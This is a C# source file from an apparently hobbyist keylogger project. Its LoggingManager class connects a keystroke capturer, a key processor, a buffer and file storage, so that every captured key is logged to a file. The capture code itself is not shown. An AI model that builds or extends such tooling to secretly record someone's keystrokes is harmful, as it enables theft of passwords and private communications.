using KeyLogger.ports;
using System;
using System.Windows.Forms;

namespace KeyLogger.use_cases;

public class LoggingManager(IKeyCapturer capturer, IKeyProcessor keyProcessor, IStorageStrategy storage, ILogBuffer logBuffer)
{
    private readonly IKeyCapturer capturer = capturer;
    private readonly IKeyProcessor keyProcessor = keyProcessor;
    private readonly ILogBuffer logBuffer = logBuffer;
    private readonly IStorageStrategy storage = storage;
    
    public void Start(string logFile)
    {
        storage.Open(logFile);
        capturer.StartCapturing();
        capturer.KeyCaptured += OnKeyCaptured;
        logBuffer.BufferFull += storage.Save;
    }
    public void Stop()
    {
        capturer.StopCapturing();
        capturer.KeyCaptured -= OnKeyCaptured;
        logBuffer.BufferFull -= storage.Save;

        if (!logBuffer.IsEmpty())
            storage.Save(logBuffer.Flush());

        storage.Close();
    }

    private void OnKeyCaptured(Keys key)
    {
        string processedKey = keyProcessor.ProcessKey(key);
        logBuffer.Add(processedKey);
    }
}

